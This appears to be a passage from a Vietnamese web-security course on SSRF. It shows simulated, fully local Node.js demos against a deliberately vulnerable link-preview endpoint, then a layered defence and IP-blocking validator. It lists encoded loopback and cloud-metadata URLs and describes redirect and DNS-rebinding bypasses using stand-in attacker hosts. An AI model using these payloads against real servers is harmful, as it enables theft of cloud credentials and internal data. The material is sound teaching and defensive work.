<p>Giờ hãy tận mắt xem SSRF diễn ra sống động qua <strong>Demo 1</strong> (<code>chay/sec-6-1-ssrf/01-ssrf-loi-va-khai-thac.mjs</code>). Script chạy 100% cục bộ trong bộ nhớ (không cài gói npm, không bắn gói tin ra mạng ngoài) và mô phỏng một mạng VPC gồm: (1) dịch vụ Cloud Metadata tại <code>169.254.169.254</code> có cả IMDSv1 lẫn IMDSv2, (2) dịch vụ quản trị nội bộ tại <code>10.0.1.25:8080</code> bị tường lửa chặn từ Internet, (3) trang đối tác hợp lệ, và (4) endpoint <code>/api/fetch-preview</code> cố ý cài lỗ hổng SSRF của LabFlow:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành chay/sec-6-1-ssrf/01-ssrf-loi-va-khai-thac.mjs</span>
<span class="tok-comment">// Chạy: node chay/sec-6-1-ssrf/01-ssrf-loi-va-khai-thac.mjs</span>
<span class="tok-comment">// Mô phỏng VPC trong bộ nhớ (100% cục bộ, không gửi gói tin ra mạng thật)</span>

const VALID_IMDSV2_TOKEN = 'imds-v2-session-token-demo-991a';
const MOCK_DNS = new Map([
  ['docs.labflow-partner.example', '93.184.216.34'],
  ['admin.internal.labflow', '10.0.1.25'],
]);

function simulatedVpcNetworkFetch(rawUrl, { method = 'GET', headers = {}, fromInternet = false } = {}) {
  const parsed = new URL(rawUrl);
  const host = parsed.hostname.replace(/^&#92;[|&#92;]$/g, '').toLowerCase();
  const ip = MOCK_DNS.get(host) || host;
  const port = parsed.port ? Number(parsed.port) : parsed.protocol === 'https:' ? 443 : 80;

  <span class="tok-comment">// Tường lửa vòng ngoài: người ngoài Internet KHÔNG thể gọi 169.254.169.254 hay 10.x</span>
  if (fromInternet &amp;&amp; (ip === '169.254.169.254' || ip.startsWith('10.'))) {
    return { status: 0, error: 'FIREWALL_DROPPED (unreachable from public internet)' };
  }

  <span class="tok-comment">// 1. Dịch vụ Cloud Metadata tại 169.254.169.254:80</span>
  if (ip === '169.254.169.254' &amp;&amp; port === 80) {
    <span class="tok-comment">// IMDSv1: chỉ cần GET thuần là lấy được khoá IAM Role tạm thời</span>
    if (method === 'GET' &amp;&amp; parsed.pathname === '/latest/meta-data/iam/security-credentials/labflow-ec2-role') {
      return {
        status: 200,
        body: JSON.stringify({
          Code: 'Success', Type: 'AWS-HMAC',
          AccessKeyId: 'ASIA_DEMO_FAKE_KEY_0001',
          SecretAccessKey: 'demo-fake-secret-key-do-not-use-998877',
          Token: 'IQoJb3JpZ2luX2RlbW9fb25seV90b2tlbg==',
          Expiration: '2026-11-30T04:00:00Z',
        }),
      };
    }
    <span class="tok-comment">// IMDSv2 (mô phỏng rút gọn: thực tế AWS dùng CÙNG đường dẫn /latest/meta-data/...,</span>
    <span class="tok-comment">// chỉ khác ở chỗ bắt buộc có token đã xin trước bằng PUT /latest/api/token)</span>
    if (method === 'GET' &amp;&amp; parsed.pathname === '/v2/latest/meta-data/iam/security-credentials/labflow-ec2-role') {
      if (headers['x-aws-ec2-metadata-token'] !== VALID_IMDSV2_TOKEN) {
        return { status: 401, body: '401 - Unauthorized (IMDSv2 requires valid PUT session token)' };
      }
      return { status: 200, body: JSON.stringify({ AccessKeyId: 'ASIA_DEMO_IMDSV2_ONLY' }) };
    }
  }

  <span class="tok-comment">// 2. Dịch vụ quản trị nội bộ 10.0.1.25:8080 (không có auth vì dev tin tưởng mạng VPC riêng)</span>
  if (ip === '10.0.1.25' &amp;&amp; port === 8080 &amp;&amp; parsed.pathname === '/internal/config') {
    return {
      status: 200,
      body: JSON.stringify({
        service: 'labflow-internal-admin',
        redisUrl: 'redis://:demo-redis-pass-123@10.0.1.15:6379',
        dbReplica: 'postgres://readonly:demo-pass@10.0.1.20:5432/labflow',
      }),
    };
  }
  <span class="tok-comment">// ... (xem mã đầy đủ tại chay/sec-6-1-ssrf/01-ssrf-loi-va-khai-thac.mjs)</span>
}

<span class="tok-comment">// Endpoint LabFlow CÓ LỖ HỔNG: mù quáng tin URL do client gửi lên</span>
function vulnerableLabFlowPreviewEndpoint({ url }) {
  const upstream = simulatedVpcNetworkFetch(url, { method: 'GET', fromInternet: false });
  return {
    httpStatus: 200, fetchedUrl: url, upstreamStatus: upstream.status,
    previewSnippet: String(upstream.body || upstream.error).slice(0, 180),
  };
}</code></pre>
<p>Output chạy thật từ lệnh <code>node chay/sec-6-1-ssrf/01-ssrf-loi-va-khai-thac.mjs</code>:</p>
<div class="out">=== Step 0 — Attacker tries reaching 169.254.169.254 directly from Internet ===
Direct result  : FIREWALL_DROPPED (unreachable from public internet)

=== Case 1 — Legitimate partner page (normal Link Preview feature) ===
Target URL     : https://docs.labflow-partner.example/rules
Upstream HTTP  : 200
Leaked preview : &lt;html&gt;&lt;head&gt;&lt;title&gt;Lab B301 Safety Rules&lt;/title&gt;&lt;/head&gt;&lt;body&gt;Welcome!&lt;/body&gt;&lt;/html&gt;

=== Case 2 — SSRF to Cloud Metadata IMDSv1 (169.254.169.254) ===
Target URL     : http://169.254.169.254/latest/meta-data/iam/security-credentials/labflow-ec2-role
Upstream HTTP  : 200
Leaked preview : {"Code":"Success","Type":"AWS-HMAC","AccessKeyId":"ASIA_DEMO_FAKE_KEY_0001","SecretAccessKey":"demo-fake-secret-key-do-not-use-998877","Token":"IQoJb3JpZ2luX2RlbW9fb25seV90b2tlbg==

=== Case 3 — Same GET SSRF against IMDSv2-enforced endpoint ===
Target URL     : http://169.254.169.254/v2/latest/meta-data/iam/security-credentials/labflow-ec2-role
Upstream HTTP  : 401
Leaked preview : 401 - Unauthorized (IMDSv2 requires valid PUT session token)

=== Case 4 — SSRF pivoting into internal admin service (10.0.1.25:8080) ===
Target URL     : http://10.0.1.25:8080/internal/config
Upstream HTTP  : 200
Leaked preview : {"service":"labflow-internal-admin","redisUrl":"redis://:demo-redis-pass-123@10.0.1.15:6379","dbReplica":"postgres://readonly:demo-pass@10.0.1.20:5432/labflow"}</div>

<p>Hãy đặt năm khối kết quả cạnh nhau để đọc thật kỹ. Ở <strong>Step 0</strong>, tường lửa vòng ngoài làm tròn nhiệm vụ. Ấy vậy mà ở <strong>Case 2</strong>, chỉ đúng một yêu cầu JSON gửi vào <code>/api/fetch-preview</code> đã đi xuyên qua LabFlow và lấy về trọn bộ khoá IAM tạm thời. Ở <strong>Case 3</strong>, việc bật <strong>IMDSv2</strong> chặn đứng chính đòn GET SSRF đó bằng mã <code>401 Unauthorized</code> — chứng minh gia cố tầng cloud là tấm lưới an toàn cực kỳ đáng giá. <em>(Lưu ý mô phỏng rút gọn: trên AWS EC2 thật, IMDSv1 và IMDSv2 dùng chung đúng một đường dẫn <code>/latest/meta-data/...</code> — demo chỉ tách tạm tiền tố <code>/v2/latest/...</code> để so sánh hai chế độ trong cùng một kịch bản; khác biệt thực sự là IMDSv2 bắt buộc gọi <code>PUT /latest/api/token</code> trước để xin token phiên rồi gửi kèm header <code>X-aws-ec2-metadata-token</code>.)</em> Và ở <strong>Case 4</strong>, ngay cả khi đã bật IMDSv2, kẻ tấn công vẫn <strong>pivot</strong> (<em>bắc cầu xâm nhập sâu hơn</em>) vào <code>10.0.1.25:8080/internal/config</code> để rút ra chuỗi kết nối Redis và PostgreSQL nội bộ — chứng minh rằng <em>chỉ bật IMDSv2 thôi không chữa khỏi SSRF</em>.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Mình tự deploy trên VPS sinh viên với Docker Compose chứ có dùng AWS EC2 đâu, lo gì SSRF."</strong> Sai hoàn toàn! Trên một VPS quen thuộc chạy Nginx + Next.js + Express + PostgreSQL + Redis trong Docker, kẻ tấn công có lỗ SSRF vẫn có thể: (1) gọi vào các cổng quản trị/giám sát/Prometheus/Spring Actuator chỉ mở trên <code>127.0.0.1</code> (<code>127.0.0.1:9090</code>, <code>127.0.0.1:8080</code>), (2) chạm tới các container anh em trên mạng cầu Docker riêng bằng chính tên dịch vụ (<code>http://minio:9000</code>, <code>http://backend:4000/internal/...</code>), (3) dò quét toàn bộ cổng mở nội bộ dựa vào chênh lệch thời gian phản hồi hoặc mã lỗi (từ chối kết nối tức thì vs treo chờ hết giờ), và (4) mượn IP máy chủ của bạn để đi tấn công bên thứ ba hoặc vượt giới hạn tần suất theo IP. Luôn coi SSRF là lỗ hổng nghiêm trọng bất kể bạn có dùng AWS hay không.</p></div>

<h3>3. Vì sao danh sách đen thất bại: IP biến thể, chuyển hướng HTTP 302 và DNS Rebinding</h3>
<p>Sau khi chứng kiến Demo 1, hầu như sinh viên hay lập trình viên mới nào cũng viết ngay một bản vá nhanh kiểu <strong>denylist</strong> (<em>danh sách đen — liệt kê các chuỗi cấm</em>):</p>
<pre><code class="language-javascript"><span class="tok-comment">// BẢN VÁ LỖI (chỉ minh hoạ — TUYỆT ĐỐI không đưa lên production!)</span>
function naiveDenylistBlocks(rawUrl) {
  const lower = rawUrl.toLowerCase();
  const forbidden = ['127.0.0.1', 'localhost', '169.254.169.254', '10.0.', 'file://'];
  return forbidden.some((bad) =&gt; lower.includes(bad));
}</code></pre>
<p>Đoạn mã nhìn rất gọn, tự thử tay với <code>http://127.0.0.1</code> và <code>http://169.254.169.254</code> thấy chặn đẹp, thế là bấm merge lên production. Tiếc là kẻ tấn công vượt qua danh sách đen kiểu chuỗi — và thậm chí cả danh sách trắng làm ẩu — trong vài giây bằng <strong>bốn họ kỹ thuật kinh điển</strong>:</p>

<ol>
  <li><strong>Biểu diễn địa chỉ IP thay thế (IPv4 và IPv6):</strong> Một địa chỉ IPv4 thực chất chỉ là một số nguyên không dấu 32-bit! Theo chuẩn URL của WHATWG (chuẩn mà <code>new URL()</code> của Node.js, trình duyệt và ngăn xếp mạng hệ điều hành đều tuân theo), cùng một địa chỉ <code>127.0.0.1</code> có thể viết thành hàng loạt hình thù khác nhau:
    <ul>
      <li>Số nguyên hệ thập phân (<em>decimal</em>): <code>127 × 256³ + 0 × 256² + 0 × 256 + 1 = 2130706433</code> → <code>http://2130706433/</code></li>
      <li>IPv4 viết rút gọn (<em>shorthand</em>): <code>http://127.1/</code> (các byte ở giữa bỏ trống tự hiểu là số 0)</li>
      <li>Hệ thập lục phân (<em>hexadecimal</em>): <code>http://0x7f.0x0.0x0.0x1/</code> hoặc <code>http://0x7f000001/</code></li>
      <li>Hệ bát phân (<em>octal</em>): <code>http://0177.0.0.1/</code> (số 0 đứng đầu báo hệ cơ số 8: <code>0177₈ = 127₁₀</code>)</li>
      <li>Cloud Metadata dạng thập phân: <code>169 × 256³ + 254 × 256² + 169 × 256 + 254 = 2852039166</code> → <code>http://2852039166/latest/meta-data/</code></li>
      <li>IPv6 ánh xạ IPv4 (<em>IPv4-mapped IPv6</em>) dạng hex: <code>http://[::ffff:a9fe:a9fe]/</code> (vì <code>169 = 0xa9</code> và <code>254 = 0xfe</code>!)</li>
      <li>Các dạng loopback thay thế: <code>http://[::1]/</code> hoặc <code>http://0.0.0.0/</code> (trên Linux và macOS thường tự đi về chính localhost).</li>
    </ul>
  </li>
  <li><strong>Chuyển hướng HTTP 3xx (gồm cả Open Redirect trên host nằm trong allowlist):</strong> Dù bạn có phân tích URL bài bản và xác nhận tên miền <code>https://promo.attacker.example/go</code> trỏ về một IP công khai an toàn, các thư viện gọi HTTP phổ biến — kể cả hàm <code>fetch()</code> có sẵn của Node (mặc định <code>redirect: 'follow'</code>) và Axios — đều tự động đi theo phản hồi <code>301</code>, <code>302</code>, <code>307</code>, <code>308</code>! Máy chủ của kẻ xấu chỉ cần trả <code>302 Found</code> kèm header <code>Location: http://169.254.169.254/latest/meta-data/...</code> là server của bạn tự động rẽ thẳng sang Cloud Metadata ở chặng số 2 mà không hề chạy lại bộ kiểm tra. <strong>Nguy hiểm hơn nữa, chiêu này xuyên thủng cả danh sách trắng tên miền chặt</strong> nếu một tên miền đối tác trong allowlist có sẵn lỗi <em>open redirect</em> (ví dụ <code>https://docs.partner.example/redirect?next=http://169.254.169.254/...</code>): chặng 1 qua mặt allowlist ngon ơ, rồi chặng 2 bị bẻ lái thẳng vào metadata nội bộ nếu bạn không chặn hoặc kiểm lại từng chặng chuyển hướng!</li>
  <li><strong>DNS Rebinding (đổi ánh xạ DNS giữa chừng — lỗi TOCTOU, viết tắt của <em>Time-of-Check to Time-of-Use</em>: khe hở giữa lúc kiểm tra và lúc dùng thật):</strong> Giả sử bạn đã vá cả IP biến thể lẫn redirect: bạn gọi <code>await dns.lookup(hostname)</code>, thấy ra IP công khai (<code>93.184.216.34</code>), yên tâm gọi tiếp <code>await fetch(url)</code>. Kẻ xấu sở hữu tên miền <code>rebind.attacker.example</code> đặt <strong>TTL</strong> (<em>Time-To-Live — thời gian lưu đệm DNS</em>) bằng <code>0</code> giây. Ở lần hỏi DNS #1 (lúc bộ kiểm tra chạy), máy chủ DNS của kẻ xấu trả <code>93.184.216.34</code> (ĐẠT!). Hai mili-giây sau, khi <code>fetch()</code> hỏi DNS lần #2 để mở kết nối TCP, đúng máy chủ DNS đó lại trả <code>169.254.169.254</code>! Lúc kiểm tra và lúc kết nối thật đã nhìn vào hai địa chỉ IP hoàn toàn khác nhau.</li>
  <li><strong>Sai khác giữa trình phân tích URL của hai thư viện (URL Parser Differentials):</strong> Các thư viện khác nhau cài đặt chuẩn phân tích URL hơi lệch nhau (WHATWG URL so với RFC 3986 hay regex tự viết). Nếu bộ kiểm tra (<em>validator</em>) đọc chuỗi URL bằng một thư viện (ví dụ regex hoặc <code>url.parse</code> cũ) rồi lại đưa nguyên chuỗi gốc cho một HTTP client khác (như <code>curl</code>, Axios hay <code>java.net.URL</code>), những chuỗi gài ký tự <code>@</code>, nhiều dấu <code>@</code> hoặc dấu gạch ngược (như <code>http://safe.example@169.254.169.254/</code> hay <code>http://169.254.169.254&#92;@safe.example/</code>) có thể làm validator tưởng host là <code>safe.example</code> (ĐẠT!) trong khi HTTP client lại mở kết nối thẳng tới <code>169.254.169.254</code>! Cách tránh duy nhất là phân tích đúng một lần bằng bộ phân tích chuẩn (<code>new URL()</code>), cấm <code>user:pass@</code> và dấu gạch ngược, rồi truyền các thành phần đã bóc tách kèm IP đã ghim thẳng cho tầng gọi mạng.</li>
</ol>

<p>Hãy xem ba đòn vượt rào đầu tiên phá nát danh sách đen non tay trong <strong>Demo 2</strong> (<code>chay/sec-6-1-ssrf/02-vuot-danh-sach-den-va-redirect.mjs</code>). Chú ý rằng chính hàm <code>new URL(item.url).hostname</code> có sẵn trong Node.js đã tự chuẩn hoá thật toàn bộ IP biến thể ngay trên máy bạn:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành chay/sec-6-1-ssrf/02-vuot-danh-sach-den-va-redirect.mjs</span>
<span class="tok-comment">// Chạy: node chay/sec-6-1-ssrf/02-vuot-danh-sach-den-va-redirect.mjs</span>

function naiveDenylistBlocks(rawUrl) {
  const lower = rawUrl.toLowerCase();
  const forbidden = ['127.0.0.1', 'localhost', '169.254.169.254', '10.0.', 'file://'];
  return forbidden.some((bad) =&gt; lower.includes(bad));
}

const obfuscatedUrls = [
  { name: 'Plain loopback (blocked)', url: 'http://127.0.0.1:8080/internal/secret' },
  { name: 'Decimal integer IP (2130706433)', url: 'http://2130706433:8080/internal/secret' },
  { name: 'Shorthand IPv4 (127.1)', url: 'http://127.1:8080/internal/secret' },
  { name: 'Hex IPv4 (0x7f.0x0.0x0.0x1)', url: 'http://0x7f.0x0.0x0.0x1:8080/internal/secret' },
  { name: 'Octal IPv4 (0177.0.0.1)', url: 'http://0177.0.0.1:8080/internal/secret' },
  { name: 'Decimal Cloud IMDS (2852039166)', url: 'http://2852039166/latest/meta-data/' },
  { name: 'IPv4-mapped IPv6 hex ([::ffff:a9fe:a9fe])', url: 'http://[::ffff:a9fe:a9fe]/latest/meta-data/' },
];
<span class="tok-comment">// Phần A thử cả 7 URL; Phần B đi theo HTTP 302 từ promo.attacker.example;</span>
<span class="tok-comment">// Phần C mô phỏng DNS TTL=0 đảo IP từ 93.184.216.34 sang 169.254.169.254.</span></code></pre>
<p>Output chạy thật từ lệnh <code>node chay/sec-6-1-ssrf/02-vuot-danh-sach-den-va-redirect.mjs</code>:</p>
<div class="out">--- PART A: IP Encoding Bypasses against Naive String Denylist ---
[Plain loopback (blocked)]
  Raw URL        : http://127.0.0.1:8080/internal/secret
  Naive denylist : BLOCKED
  URL.hostname   : 127.0.0.1
  Fetch result   : SKIPPED (blocked by string match)
[Decimal integer IP (2130706433)]
  Raw URL        : http://2130706433:8080/internal/secret
  Naive denylist : BYPASSED!
  URL.hostname   : 127.0.0.1
  Fetch result   : HTTP 200 -&gt; {"secret":"INTERNAL_ADMIN_TOKEN_DEMO_7744"}
[Shorthand IPv4 (127.1)]
  Raw URL        : http://127.1:8080/internal/secret
  Naive denylist : BYPASSED!
  URL.hostname   : 127.0.0.1
  Fetch result   : HTTP 200 -&gt; {"secret":"INTERNAL_ADMIN_TOKEN_DEMO_7744"}
[Hex IPv4 (0x7f.0x0.0x0.0x1)]
  Raw URL        : http://0x7f.0x0.0x0.0x1:8080/internal/secret
  Naive denylist : BYPASSED!
  URL.hostname   : 127.0.0.1
  Fetch result   : HTTP 200 -&gt; {"secret":"INTERNAL_ADMIN_TOKEN_DEMO_7744"}
[Octal IPv4 (0177.0.0.1)]
  Raw URL        : http://0177.0.0.1:8080/internal/secret
  Naive denylist : BYPASSED!
  URL.hostname   : 127.0.0.1
  Fetch result   : HTTP 200 -&gt; {"secret":"INTERNAL_ADMIN_TOKEN_DEMO_7744"}
[Decimal Cloud IMDS (2852039166)]
  Raw URL        : http://2852039166/latest/meta-data/
  Naive denylist : BYPASSED!
  URL.hostname   : 169.254.169.254
  Fetch result   : HTTP 200 -&gt; {"AccessKeyId":"ASIA_DEMO_FAKE_KEY_0001","SecretAccessKey":"demo-fake-secret"}
[IPv4-mapped IPv6 hex ([::ffff:a9fe:a9fe])]
  Raw URL        : http://[::ffff:a9fe:a9fe]/latest/meta-data/
  Naive denylist : BYPASSED!
  URL.hostname   : [::ffff:a9fe:a9fe]
  Fetch result   : HTTP 200 -&gt; {"AccessKeyId":"ASIA_DEMO_FAKE_KEY_0001","SecretAccessKey":"demo-fake-secret"}

--- PART B: HTTP 302 Redirect Bypass (fetch follows redirects by default) ---
Initial URL    : https://promo.attacker.example/go
Naive denylist : BYPASSED (initial host looks public)
Final URL      : http://169.254.169.254/latest/meta-data/iam/security-credentials/labflow-ec2-role
Final HTTP     : 200
Leaked secret  : {"AccessKeyId":"ASIA_DEMO_FAKE_KEY_0001","SecretAccessKey":"demo-fake-secret"}

--- PART C: DNS Rebinding (TOCTOU — Time of Check vs Time of Use) ---
Step 1 (Check) : DNS(rebind.attacker.example) -&gt; 93.184.216.34 -&gt; validator says: ALLOW
Step 2 (Use)   : fetch() resolves DNS again -&gt; 169.254.169.254 -&gt; connects straight to Cloud IMDS!</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Kiểm tra <code>dns.lookup(hostname)</code> một lần rồi vẫn gọi <code>fetch(url)</code> bình thường.</strong> Ngay cả lập trình viên có kinh nghiệm cũng hay sập bẫy này! Gọi <code>dns.lookup</code> để xem IP có phải nội bộ không rồi ném nguyên chuỗi <code>url</code> gốc cho <code>fetch(url)</code> sẽ sinh ra <em>hai lần tra cứu DNS tách biệt</em> — để hở đúng khe thời gian TOCTOU cho đòn DNS Rebinding. Tệ hơn nữa, nếu gọi <code>dns.lookup(hostname)</code> mà quên cờ <code>{ all: true }</code> thì bạn chỉ kiểm tra duy nhất một bản ghi; kẻ xấu cấu hình tên miền trả về song song 1 IP công khai và 1 IP nội bộ là dễ dàng lọt lưới ở lần gọi thứ hai. Luôn kiểm tra <strong>mọi</strong> bản ghi trả về và <strong>ghim cứng IP (IP pinning)</strong> đã duyệt vào thẳng socket chiều đi (hoặc đẩy lưu lượng qua một egress proxy chặn IP ngay lúc thiết lập kết nối).</p></div>

<h3>4. Phòng thủ SSRF chuẩn production: Danh sách trắng, ghim IP và 5 lớp bảo vệ</h3>
<p>Phòng thủ SSRF ngoài đời thật không bao giờ chỉ là một dòng regex. Theo khuyến nghị của <strong>OWASP SSRF Prevention Cheat Sheet</strong>, bạn kết hợp <strong>năm lớp phòng thủ bổ trợ cho nhau</strong> tuỳ vào việc tính năng của bạn chỉ gọi đối tác quen hay phải gọi URL công khai bất kỳ:</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Lớp 1 · Thiết kế bỏ hẳn URL</span><span class="lz-v">Câu hỏi đầu tiên luôn là: <em>client có thật sự cần gửi nguyên URL không?</em> Nếu ứng dụng chỉ lấy dữ liệu từ vài đối tác cố định hay mẫu sẵn có, hãy chỉ nhận một mã ID hoặc enum (<code>templateId = "rules-b301"</code>) rồi tự ánh xạ ở server — SSRF biến mất hoàn toàn.</span></div>
  <div class="lz-layer"><span class="lz-k">Lớp 2 · Danh sách trắng chặt (Allowlist)</span><span class="lz-v">Phân tích bằng chuẩn <code>new URL()</code>. Chỉ cho phép giao thức <code>https:</code>, cổng <code>443</code>, cấm thông tin đăng nhập nhúng trong URL (<code>user:pass@</code>), và — bất cứ khi nào biết trước đích đến — đối chiếu <code>hostname</code> khớp chính xác với một <code>Set</code> danh sách trắng.</span></div>
  <div class="lz-layer"><span class="lz-k">Lớp 3 · Kiểm DNS + Ghim IP + Cấm Redirect</span><span class="lz-v">Phân giải TOÀN BỘ bản ghi A/AAAA bằng <code>dns.lookup(host, { all: true })</code>. Chặn mọi dải IPv4/IPv6 riêng tư, loopback, <strong>CGNAT</strong> (<em>Carrier-Grade NAT — dải địa chỉ chia sẻ nhà mạng 100.64.0.0/10</em>), link-local, multicast, NAT64 và IPv4-mapped IPv6. Ghim thẳng IP đã duyệt vào móc <code>lookup</code> của socket, chặn tự động redirect (<code>3xx</code>), và khoá trần timeout + <code>maxBytes</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">Lớp 4 · Gia cố Cloud &amp; Xác thực nội bộ</span><span class="lz-v">Bắt buộc dùng <strong>AWS IMDSv2</strong> (tắt IMDSv1, đặt <code>HttpPutResponseHopLimit=1</code> khi phù hợp), áp dụng quyền tối thiểu cho IAM Role, và yêu cầu xác thực trên mọi dịch vụ admin/Redis/DB nội bộ (tư duy <strong>Zero Trust</strong> — không mặc định tin cả mạng bên trong).</span></div>
  <div class="lz-layer"><span class="lz-k">Lớp 5 · Tường lửa chiều đi (Egress Firewall)</span><span class="lz-v">Đưa các tác vụ gọi URL không tin cậy (link preview, webhook, render PDF) ra một container/subnet tách biệt đi qua <strong>egress proxy</strong> (<em>máy chủ trung gian kiểm soát lưu lượng chiều đi</em>) hoặc tường lửa chặn cứng mọi gói tin đi ra dải RFC 1918, <code>127.0.0.0/8</code> và <code>169.254.0.0/16</code>.</span></div>
</div>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-6-1-ssrf-a2.webp" alt="So sánh giữa phòng thủ SSRF bằng danh sách đen mong manh (bị vượt qua bởi IP biến thể, chuyển hướng HTTP 302 và DNS rebinding) với phòng thủ nhiều lớp chuẩn production (danh sách trắng nghiêm ngặt, phân giải DNS kèm ghim IP, chặn redirect, bắt buộc IMDSv2 và tường lửa chiều đi egress)."></p>
<p><em>Hình trên:</em> đối chiếu trực quan giữa danh sách đen mong manh (bên trái) và phòng thủ nhiều lớp chuẩn production (bên phải). Chú ý cách tầng ứng dụng (danh sách trắng + ghim IP + chặn redirect) đứng chắn chung với IMDSv2 và tường lửa chiều đi để không một sơ sót đơn lẻ nào làm vỡ trận.</p>

<p><strong>Hai trường hợp bắt buộc phải phân biệt khi thiết kế kiến trúc:</strong></p>
<ul>
  <li><strong>Trường hợp A — Đích đến đã biết trước (API đối tác như Stripe API / VNPay API, Slack incoming webhook, máy chủ CDN):</strong> LUÔN dùng <strong>Danh sách trắng tên miền (Hostname Allowlist)</strong> đối chiếu khớp chính xác trong một <code>Set</code> (không bao giờ dùng kiểm tra chuỗi con hay regex kiểu bắt đầu bằng...), ĐỒNG THỜI vẫn chặn redirect và kiểm tra IP sau phân giải DNS phòng khi bản ghi DNS của đối tác bị chiếm quyền.</li>
  <li><strong>Trường hợp B — URL công khai bất kỳ (Link Preview, trình đọc RSS, webhook do người dùng tự khai báo):</strong> Bạn không thể liệt kê trước mọi trang web trên Trái Đất. Lúc này Lớp 3 (chỉ <code>https:</code> + cổng <code>443</code> + chặn đầy đủ dải CIDR IPv4/IPv6 + ghim IP vào socket + chặn redirect + giới hạn thời gian và dung lượng) kết hợp Lớp 4 (IMDSv2) và Lớp 5 (tường lửa/proxy chiều đi tách biệt) là bắt buộc.</li>
</ul>

<p><em>Giải thích nhanh cú pháp Node.js trước khi đọc Demo 3:</em> có ba kỹ thuật chuẩn không cần cài thư viện ngoài được dùng trong bộ kiểm tra của chúng ta:</p>
<ul>
  <li><strong>Mặt nạ bit không dấu 32-bit để kiểm tra dải CIDR IPv4:</strong> <code>const mask = prefixLen === 0 ? 0 : (~0 &lt;&lt; (32 - prefixLen)) &gt;&gt;&gt; 0;</code> — trong JavaScript, phép toán bit mặc định trả về số nguyên 32-bit <em>có dấu</em>, nên dịch phải không dấu <code>&gt;&gt;&gt; 0</code> sẽ ép mặt nạ bit sang số nguyên 32-bit <em>không dấu</em> (ví dụ <code>/16</code> thành <code>0xffff0000</code>), giúp ta so <code>(ipNum &amp; mask) === (baseNum &amp; mask)</code> chính xác mà không cần cài gói ngoài.</li>
  <li><strong>Móc <code>lookup</code> tuỳ chỉnh trong <code>node:http</code> / <code>node:https</code>:</strong> truyền <code>lookup: (_host, opts, cb) =&gt; { if (typeof opts === 'function') return opts(null, address, family); if (opts?.all) return cb(null, [{ address, family }]); cb(null, address, family); }</code> (với <code>address = target.pinned.address</code>, <code>family = target.pinned.family</code>) ép socket TCP của Node kết nối <em>thẳng tới đúng IP đã kiểm duyệt</em>, đồng thời vẫn giữ nguyên tên miền gốc trong header <code>Host</code> và bước xác thực chứng chỉ TLS <strong>SNI</strong> (<em>Server Name Indication — tên miền khai báo khi bắt tay HTTPS</em>)! Đặc biệt lưu ý nhánh <code>if (opts?.all)</code> là <strong>bắt buộc từ Node.js 20 trở lên</strong>: từ bản 20, <code>net.connect</code> (qua <code>autoSelectFamily</code>) gọi <code>lookup</code> với <code>opts.all = true</code> và đòi callback trả về một <em>mảng</em> <code>[{ address, family }]</code> — nếu chỉ gọi trần <code>cb(null, address, family)</code> sẽ văng lỗi <code>ERR_INVALID_IP_ADDRESS</code> (xem dòng 226–236 trong tệp Demo 3).</li>
  <li><strong>Cổng kiểm tra tệp chạy trực tiếp (Entrypoint guard):</strong> <code>if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href)</code> giúp Demo 3 tự chạy 8 tình huống minh hoạ khi bạn gọi trực tiếp (<code>node 03-...mjs</code> trên cả macOS, Linux và Windows), nhưng giữ im lặng khi Demo 4 import các hàm <code>safeFetch</code> và <code>isBlockedIp</code> để chạy test tự động.</li>
</ul>

<p>Dưới đây là các hàm cốt lõi trong <strong>Demo 3</strong> (<code>chay/sec-6-1-ssrf/03-phong-thu-ssrf-chuan-production.mjs</code>) — để ý dòng đánh dấu <code>// TODO (Bai tap Thuc hanh)</code> bên trong <code>safeFetch</code> mà bạn sẽ tự hoàn thiện ở phần Thực hành cuối bài:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành chay/sec-6-1-ssrf/03-phong-thu-ssrf-chuan-production.mjs</span>
<span class="tok-comment">// Chạy: node chay/sec-6-1-ssrf/03-phong-thu-ssrf-chuan-production.mjs</span>
import dns from 'node:dns/promises';
import http from 'node:http';
import https from 'node:https';
import net from 'node:net';

const BLOCKED_IPV4_CIDRS = [
  ['0.0.0.0', 8], ['10.0.0.0', 8], ['100.64.0.0', 10], ['127.0.0.0', 8],
  ['169.254.0.0', 16], ['172.16.0.0', 12], ['192.0.0.0', 24], ['192.0.2.0', 24],
  ['192.168.0.0', 16], ['198.18.0.0', 15], ['198.51.100.0', 24],
  ['203.0.113.0', 24], ['224.0.0.0', 4], ['240.0.0.0', 4],
];

export function isBlockedIp(rawIp) {
  const ip = String(rawIp || '').trim().replace(/^&#92;[|&#92;]$/g, '');
  const version = net.isIP(ip);
  if (version === 4) {
    const num = ipv4ToUint32(ip);
    if (num === null) return true;
    return BLOCKED_IPV4_CIDRS.some(([base, prefix]) =&gt; inIpv4Cidr(num, base, prefix));
  }
  if (version === 6) {
    const g = expandIpv6(ip);
    if (!g) return true;
    if (g.every((x) =&gt; x === 0) || (g.slice(0, 7).every((x) =&gt; x === 0) &amp;&amp; g[7] === 1)) return true;
    <span class="tok-comment">// Bóc IPv4-mapped IPv6 (::ffff:0:0/96) &amp; NAT64 (64:ff9b::/96) để kiểm lại bằng luật IPv4</span>
    const isV4Mapped = g.slice(0, 5).every((x) =&gt; x === 0) &amp;&amp; g[5] === 0xffff;
    const isNat64 = g[0] === 0x0064 &amp;&amp; g[1] === 0xff9b &amp;&amp; g[2] === 0 &amp;&amp; g[3] === 0 &amp;&amp; g[4] === 0 &amp;&amp; g[5] === 0;
    if (isV4Mapped || isNat64) {
      const v4 = ((g[6] &gt;&gt;&gt; 8) &amp; 255) + '.' + (g[6] &amp; 255) + '.' + ((g[7] &gt;&gt;&gt; 8) &amp; 255) + '.' + (g[7] &amp; 255);
      return isBlockedIp(v4);
    }
    if ((g[0] &amp; 0xfe00) === 0xfc00) return true; <span class="tok-comment">// fc00::/7 (ULA — địa chỉ cục bộ duy nhất)</span>
    if ((g[0] &amp; 0xffc0) === 0xfe80) return true; <span class="tok-comment">// fe80::/10 (Link-Local)</span>
    if ((g[0] &amp; 0xff00) === 0xff00) return true; <span class="tok-comment">// ff00::/8 (Multicast)</span>
    return false;
  }
